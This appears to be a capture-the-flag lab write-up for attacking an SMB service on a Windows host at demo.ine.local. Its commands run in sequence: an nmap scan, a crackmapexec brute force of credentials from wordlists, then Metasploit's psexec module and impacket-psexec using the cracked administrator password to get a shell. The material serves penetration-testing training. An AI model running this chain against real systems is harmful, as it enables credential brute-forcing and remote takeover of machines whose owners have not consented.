# Windows: SMB Server PSexec

## Lab Environment

In this lab environment, you will be provided with GUI access to a Kali machine. The target machine will be accessible at **demo.ine.local**.

Your task is to fingerprint the SMB service using the tools available on the Kali machine and then exploit the vulnerability using the Metasploit framework. You need to find valid credentials to access the SMB service and abuse the service with available SMB Metasploit exploitation modules.

**Objective:** Exploit the SMB service to get a meterpreter session on the target and retrieve the flag!

## Tools

* Metasploit Framework
* Nmap

## Writeup

```sh
nmap -sSVC demo.ine.local
```

<figure><img src="../../../../../.gitbook/assets/image (448).png" alt=""><figcaption></figcaption></figure>

```
crackmapexec smb demo.ine.local -u /usr/share/wordlists/metasploit/common_users.txt -p /usr/share/wordlists/metasploit/unix_passwords.txt --continue-on-success | grep "+"
```

<figure><img src="../../../../../.gitbook/assets/image (450).png" alt=""><figcaption></figcaption></figure>

### Metasploit

```
msfconsole -q
use exploit/windows/smb/psexec
set rhosts demo.ine.local
set smbuser administrator
set smbpass qwertyuiop
run
```

<figure><img src="../../../../../.gitbook/assets/image (452).png" alt=""><figcaption></figcaption></figure>

### Imapcket-psexec

```sh
impacket-psexec EC2AMAZ-408S766/administrator:qwertyuiop@demo.ine.local
```

<figure><img src="../../../../../.gitbook/assets/image (451).png" alt=""><figcaption></figcaption></figure>
